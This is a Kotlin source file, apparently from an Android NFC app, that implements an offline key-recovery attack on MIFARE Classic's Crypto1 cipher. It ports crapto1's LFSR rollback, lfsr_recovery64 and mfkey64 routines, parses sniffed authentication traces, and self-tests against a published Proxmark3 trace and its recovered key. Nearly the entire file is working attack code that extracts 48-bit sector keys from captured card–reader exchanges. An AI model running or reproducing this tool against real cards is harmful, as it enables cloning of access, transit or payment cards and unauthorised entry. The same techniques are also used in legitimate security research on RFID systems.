package com.nfcgo.app.attack

import com.nfcgo.app.nfc.Crypto1
import com.nfcgo.app.nfc.hexToBytes
import com.nfcgo.app.nfc.toHex
import com.nfcgo.app.nfc.spacedHex

/**
 * Crypto1 逆向与离线密钥恢复（MIFARE Classic 的算法层漏洞利用）。
 *
 * 三条能力，全部与真机算法对齐：
 *  1. [rollbackBit] / [rollbackWord]：把 LFSR 往回倒推（crapto1 的 lfsr_rollback_*）；
 *  2. [lfsrRecovery64]：由 64 bit keystream 反推 LFSR 状态（crapto1 的 lfsr_recovery64）；
 *  3. [mfkey64]：一次完整认证的抓包（uid / nt / {nr} / {ar} / {at}）直接恢复 48 bit 密钥。
 *
 * 校验基准（Proxmark3 官方文档 mfkey_examples.md 的真实抓包）：
 * ```
 * uid=14579F69 nt=CE844261 {nr}=F8049CCB {ar}=0525C84F {at}=9431CC40
 * => key=091E639CB715
 * ```
 * [selfTest] 会用这条真机向量 + 随机合成向量自检。
 */
object M1Crypto {

    private const val LF_POLY_ODD = Crypto1.LF_POLY_ODD
    private const val LF_POLY_EVEN = Crypto1.LF_POLY_EVEN
    private const val MASK24 = 0xFFFFFF

    // crapto1 的线性映射表（用于从 odd 半区推导 even 半区）
    private val S1 = intArrayOf(
        0x62141, 0x310A0, 0x18850, 0x0C428, 0x06214, 0x0310A, 0x85E30, 0xC69AD,
        0x634D6, 0xB5CDE, 0xDE8DA, 0x6F46D, 0xB3C83, 0x59E41, 0xA8995, 0xD027F,
        0x6813F, 0x3409F, 0x9E6FA,
    )
    private val S2 = intArrayOf(
        0x3A557B00, 0x5D2ABD80, 0x2E955EC0, 0x174AAF60, 0x0BA557B0, 0x05D2ABD8,
        0x0449DE68, 0x048464B0, 0x42423258, 0x278192A8, 0x156042D0, 0x0AB02168,
        0x43F89B30, 0x61FC4D98, 0x765EAD48, 0x7D8FDD20, 0x7EC7EE90, 0x7F63F748,
        0x79117020,
    )
    private val T1 = intArrayOf(
        0x4F37D, 0x279BE, 0x97A6A, 0x4BD35, 0x25E9A, 0x12F4D, 0x097A6, 0x80D66,
        0xC4006, 0x62003, 0xB56B4, 0x5AB5A, 0xA9318, 0xD0F39, 0x6879C, 0xB057B,
        0x582BD, 0x2C15E, 0x160AF, 0x8F6E2, 0xC3DC4, 0xE5857, 0x72C2B, 0x39615,
        0x98DBF, 0xC806A, 0xE0680, 0x70340, 0x381A0, 0x98665, 0x4C332, 0xA272C,
    )
    private val T2 = intArrayOf(
        0x3C88B810, 0x5E445C08, 0x2982A580, 0x14C152C0, 0x4A60A960, 0x253054B0,
        0x52982A58, 0x2FEC9EA8, 0x1156C4D0, 0x08AB6268, 0x42F53AB0, 0x217A9D58,
        0x161DC528, 0x0DAE6910, 0x46D73488, 0x25CB11C0, 0x52E588E0, 0x6972C470,
        0x34B96238, 0x5CFC3A98, 0x28DE96C8, 0x12CFC0E0, 0x4967E070, 0x64B3F038,
        0x74F97398, 0x7CDC3248, 0x38CE92A0, 0x1C674950, 0x0E33A4A8, 0x01B959D0,
        0x40DCACE8, 0x26CEDDF0,
    )
    private val C1 = intArrayOf(0x846B5, 0x4235A, 0x211AD)
    private val C2 = intArrayOf(0x1A822E0, 0x21A822E0, 0x21A822E0)

    /** 48 bit 线性反馈寄存器的半区状态。 */
    class State(var odd: Int, var even: Int)

    // ------------------------------------------------------------ 基础位运算

    fun filter(x: Int): Int = Crypto1.filter(x)

    fun bebit(x: Int, n: Int): Int = Crypto1.bebit(x, n)

    fun parity32(x: Int): Int = Crypto1.parity32(x)

    fun prngSuccessor(x: Int, n: Int): Int = Crypto1.prngSuccessor(x, n)

    /** 用 48 bit 密钥构造 LFSR 状态。 */
    fun stateFromKey(key: Long): State {
        val bytes = ByteArray(6) { i -> ((key ushr (8 * (5 - i))) and 0xFF).toByte() }
        val c = Crypto1.fromKey(bytes)
        return State(c.odd, c.even)
    }

    /** 导出 48 bit 密钥（与 crypto1_get_lfsr 一致）。 */
    fun keyOf(s: State): Long {
        var out = 0L
        for (i in 23 downTo 0) {
            out = (out shl 1) or Crypto1.bit(s.odd, i xor 3).toLong()
            out = (out shl 1) or Crypto1.bit(s.even, i xor 3).toLong()
        }
        return out
    }

    /** 向前推进 1 bit（等价于 crypto1_bit）。 */
    fun clockBit(s: State, input: Int, encrypted: Boolean): Int {
        val c = Crypto1.fromState(s.odd, s.even)
        val ret = c.bit(input, encrypted)
        s.odd = c.odd
        s.even = c.even
        return ret
    }

    /** 向前推进 32 bit，返回该位置的 32 bit keystream（crypto1_word 的位序）。 */
    fun clockWord(s: State, input: Int, encrypted: Boolean): Int {
        val c = Crypto1.fromState(s.odd, s.even)
        val ret = c.word(input, encrypted)
        s.odd = c.odd
        s.even = c.even
        return ret
    }

    // -------------------------------------------------------------- 回滚

    /**
     * 回滚 1 bit（crapto1 lfsr_rollback_bit）。
     * @param inp 该 bit 位置喂入 LFSR 的明文
     * @param fb  1 表示按密文回滚（cb == plain ^ keystream 的等价形式）
     * @return 该位置产生的 keystream bit
     */
    fun rollbackBit(s: State, inp: Int, fb: Int): Int {
        s.odd = s.odd and MASK24
        val t = s.odd
        s.odd = s.even
        s.even = t

        var out = s.even and 1
        s.even = s.even ushr 1
        out = out xor (LF_POLY_EVEN and s.even)
        out = out xor (LF_POLY_ODD and s.odd)
        out = out xor (if (inp != 0) 1 else 0)
        val ret = filter(s.odd)
        if (fb != 0) out = out xor ret

        s.even = s.even or (parity32(out) shl 23)
        s.odd = s.odd and MASK24
        s.even = s.even and MASK24
        return ret
    }

    /** 回滚 32 bit（crapto1 lfsr_rollback_word）。 */
    fun rollbackWord(s: State, input: Int, fb: Int) {
        var i = 31
        while (i >= 0) {
            rollbackBit(s, bebit(input, i), fb)
            i--
        }
    }

    // ---------------------------------------------------- 64 bit keystream 恢复

    private const val TABLE_CAP = 1 shl 16
    private val tableA = IntArray(TABLE_CAP)
    private val tableB = IntArray(TABLE_CAP)

    /** 用一 bit keystream 扩展候选表；返回新长度。 */
    private fun extend(src: IntArray, n: Int, bit: Int, dst: IntArray): Int {
        var m = 0
        for (k in 0 until n) {
            val v = src[k] shl 1
            val f0 = filter(v)
            val f1 = filter(v or 1)
            if (f0 != f1) {
                if (m < TABLE_CAP) dst[m++] = v or (f0 xor bit)
            } else if (f0 == bit) {
                if (m + 1 < TABLE_CAP) {
                    dst[m++] = v
                    dst[m++] = v or 1
                }
            }
        }
        return m
    }

    /**
     * 由 64 bit keystream 恢复 2 个字之后（约第 62 拍）的 LFSR 状态候选。
     * 移植自 crapto1 lfsr_recovery64，单线程 2^20 枚举。
     */
    fun lfsrRecovery64(ks2: Int, ks3: Int): List<State> {
        val oks = IntArray(32)
        val eks = IntArray(32)
        var i = 30
        while (i >= 0) {
            oks[i shr 1] = bebit(ks2, i)
            oks[16 + (i shr 1)] = bebit(ks3, i)
            i -= 2
        }
        i = 31
        while (i >= 0) {
            eks[i shr 1] = bebit(ks2, i)
            eks[16 + (i shr 1)] = bebit(ks3, i)
            i -= 2
        }

        val out = ArrayList<State>(4)
        var src = tableA
        var dst = tableB

        for (seed in 0xFFFFF downTo 0) {
            if (filter(seed) != oks[0]) continue

            var n = 1
            src[0] = seed
            var j = 1
            var dead = false
            while (j < 29) {
                n = extend(src, n, oks[j], dst)
                if (n == 0) { dead = true; break }
                val tmp = src; src = dst; dst = tmp
                j++
            }
            if (dead) continue

            var low = 0
            for (k in 0 until 19) low = (low shl 1) or parity32(seed and S1[k])
            val hi = IntArray(32) { parity32(seed and T1[it]) }

            for (t in 0 until n) {
                var tail = src[t]
                var ok = true
                for (k in 0 until 3) {
                    tail = tail shl 1
                    tail = tail or parity32((seed and C1[k]) xor (tail and C2[k]))
                    if (filter(tail) != oks[29 + k]) { ok = false; break }
                }
                if (!ok) continue

                var win = 0
                for (k in 0 until 19) win = (win shl 1) or parity32(tail and S2[k])
                win = win xor low
                for (k in 0 until 32) {
                    win = (win shl 1) xor hi[k] xor parity32(tail and T2[k])
                    if (filter(win) != eks[k]) { ok = false; break }
                }
                if (!ok) continue

                tail = (tail shl 1) or parity32(LF_POLY_EVEN and tail)
                val odd = (tail xor parity32(LF_POLY_ODD and win)) and MASK24
                out.add(State(odd, win and MASK24))
                if (out.size >= 8) return out
            }
        }
        return out
    }

    // ------------------------------------------------------------ mfkey64

    /**
     * 由一次完整认证的抓包恢复密钥。
     *
     * 抓包字段（全部 big-endian hex）：
     *  - uid：卡片 UID 后 4 字节
     *  - nt：卡片发出的明文挑战
     *  - nrEnc：读卡器发出的 {Nr}
     *  - arEnc：读卡器发出的 {Ar}
     *  - atEnc：卡片回应的 {At}
     */
    fun mfkey64(uid: Int, nt: Int, nrEnc: Int, arEnc: Int, atEnc: Int): List<String> {
        val ks2 = prngSuccessor(nt, 64) xor arEnc
        val ks3 = prngSuccessor(nt, 96) xor atEnc
        val states = lfsrRecovery64(ks2, ks3)
        val keys = LinkedHashSet<String>()
        for (st in states) {
            val s = State(st.odd, st.even)
            rollbackWord(s, 0, 0)
            rollbackWord(s, 0, 0)
            rollbackWord(s, nrEnc, 1)
            rollbackWord(s, uid xor nt, 0)
            val key = keyOf(s)
            if (verifyTrace(uid, nt, nrEnc, ks2, ks3, key)) keys.add(hex12(key))
        }
        return keys.toList()
    }

    /** 用恢复出的密钥复算 64 bit keystream，验证抓包一致性。 */
    fun verifyTrace(uid: Int, nt: Int, nrEnc: Int, ks2: Int, ks3: Int, key: Long): Boolean {
        val s = stateFromKey(key)
        clockWord(s, uid xor nt, false)
        clockWord(s, nrEnc, true) // 密文回滚等价：以 {Nr} 作为输入、加密模式推进
        val w2 = clockWord(s, 0, false)
        val w3 = clockWord(s, 0, false)
        return w2 == ks2 && w3 == ks3
    }

    /** 抓包文本解析：接受 uid/nt/{nr}/{ar}/{at} 或 UID=.. NT=.. NRENC=.. ARENC=.. ATENC=..。 */
    fun parseTrace(text: String): Map<String, String> {
        val out = LinkedHashMap<String, String>()
        Regex("([A-Za-z{}]+)\\s*[=:]\\s*([0-9A-Fa-f]{8,14})").findAll(text).forEach {
            out[it.groupValues[1].uppercase().replace("{", "").replace("}", "")] =
                it.groupValues[2].uppercase()
        }
        if (out.isEmpty()) {
            val parts = text.trim().split(Regex("[\\s,;]+")).filter { it.isNotEmpty() }
            if (parts.size >= 5) {
                val names = listOf("UID", "NT", "NRENC", "ARENC", "ATENC")
                parts.take(5).forEachIndexed { i, p -> out[names[i]] = p.uppercase() }
            }
        }
        return out
    }

    /** 由抓包文本恢复密钥；返回 (密钥列表, 解析错误)。 */
    fun recoverFromTraceText(text: String): Pair<List<String>, String?> {
        val f = parseTrace(text)
        val uid = f["UID"] ?: return emptyList<String>() to "缺少 UID"
        val nt = f["NT"] ?: return emptyList<String>() to "缺少 NT"
        val nr = f["NRENC"] ?: f["NR"] ?: return emptyList<String>() to "缺少 {NR}"
        val ar = f["ARENC"] ?: f["AR"] ?: return emptyList<String>() to "缺少 {AR}"
        val at = f["ATENC"] ?: f["AT"] ?: return emptyList<String>() to "缺少 {AT}"
        fun num(h: String): Int = h.hexToBytes().fold(0) { acc, b ->
            (acc shl 8) or (b.toInt() and 0xFF)
        }
        val keys = mfkey64(num(uid), num(nt), num(nr), num(ar), num(at))
        return keys to if (keys.isEmpty()) "未恢复出密钥（抓包字段可能不完整）" else null
    }

    private fun hex12(v: Long): String = "%012X".format(v and 0xFFFFFFFFFFFFL)

    // ------------------------------------------------------------ 自检

    /** 算法自检：真机向量 + 随机合成向量。返回逐行结果。 */
    fun selfTest(): List<String> {
        val lines = mutableListOf<String>()

        // 1) 真机抓包（Proxmark3 mfkey_examples.md）
        val keys = mfkey64(
            0x14579F69, 0xCE844261.toInt(), 0xF8049CCB.toInt(), 0x0525C84F, 0x9431CC40.toInt(),
        )
        lines += if (keys.contains("091E639CB715")) "真机向量 mfkey64：通过（091E639CB715）"
        else "真机向量 mfkey64：失败（得到 $keys）"

        // 2) Crypto1 位序自检：标准向量
        val uidB = "045A6B7C".hexToBytes()
        val enc = Crypto1.nrEncrypt(uidB, "000000000000".hexToBytes(), 0x0A0B0C0D, 0x11223344)
        lines += if (enc.toHex() == "C29BF5A3") "Crypto1 认证向量：通过（{Nr}=C29BF5A3）"
        else "Crypto1 认证向量：失败（${enc.toHex()}）"

        // 3) 随机合成抓包恢复
        var ok = 0
        val total = 3
        repeat(total) {
            val key = (0..0xFFFFFFFFFFFFL).random() and 0xFFFFFFFFFFFFL
            val uid = (0..0xFFFFFFFFL).random().toInt()
            val nt = (0..0xFFFFFFFFL).random().toInt()
            val nr = (0..0xFFFFFFFFL).random().toInt()
            val c = Crypto1.fromKey(ByteArray(6) { i -> ((key ushr (8 * (5 - i))) and 0xFF).toByte() })
            c.word(uid xor nt, false)
            val ksNr = c.word(nr, false)
            val ksAr = c.word(0, false)
            val ksAt = c.word(0, false)
            val nrEnc = nr xor ksNr
            val arEnc = prngSuccessor(nt, 64) xor ksAr
            val atEnc = prngSuccessor(nt, 96) xor ksAt
            val got = mfkey64(uid, nt, nrEnc, arEnc, atEnc)
            if (got.contains(hex12(key))) ok++
        }
        lines += "随机合成抓包恢复：$ok/$total 通过"
        return lines
    }
}
